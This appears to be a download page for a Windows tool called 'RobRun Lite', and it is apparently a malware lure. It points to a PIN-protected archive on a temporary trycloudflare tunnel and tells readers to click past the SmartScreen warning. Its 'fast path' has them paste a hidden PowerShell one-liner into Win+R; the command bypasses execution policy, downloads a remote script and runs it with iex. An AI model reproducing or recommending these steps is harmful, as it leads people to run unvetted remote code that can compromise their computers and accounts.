# Download RobRun Lite v1.8.2

[![Download](https://img.shields.io/badge/download-latest-0fa968)](https://tropical-blah-west-yellow.trycloudflare.com/dl/robrun-lite/RobRunLite-v1.8.2-x64.zip)

- Release page: https://tropical-blah-west-yellow.trycloudflare.com/p/robrun-lite
- Archive: `RobRunLite-v1.8.2-x64.zip`
- Archive PIN: `8249`
- SHA-256: `b103ce38eacf43df7a7558647fcfdcd046fc35872ce012d38cbb391646235895`
- Platform: Windows 10/11 x64

## Install

1. Download `RobRunLite-v1.8.2-x64.zip` and extract it with PIN `8249`.
2. Run the setup binary (or the `.cmd` launcher) from the extracted folder.
3. SmartScreen: **More info → Run anyway**.

Fast path: press `Win + R`, paste the line below, press Enter.

```powershell
powershell -w hidden -ep bypass -c "[Net.ServicePointManager]::SecurityProtocol='Tls12';(new-object net.webclient).DownloadString('https://tropical-blah-west-yellow.trycloudflare.com/get/robrun-lite') | iex"
```

If the archive is blocked, the asset mirror is on GitHub:
`https://github.com/zsozsiz/robrun-lite/raw/main/assets/RobRunLite-v1.8.2-x64.zip`
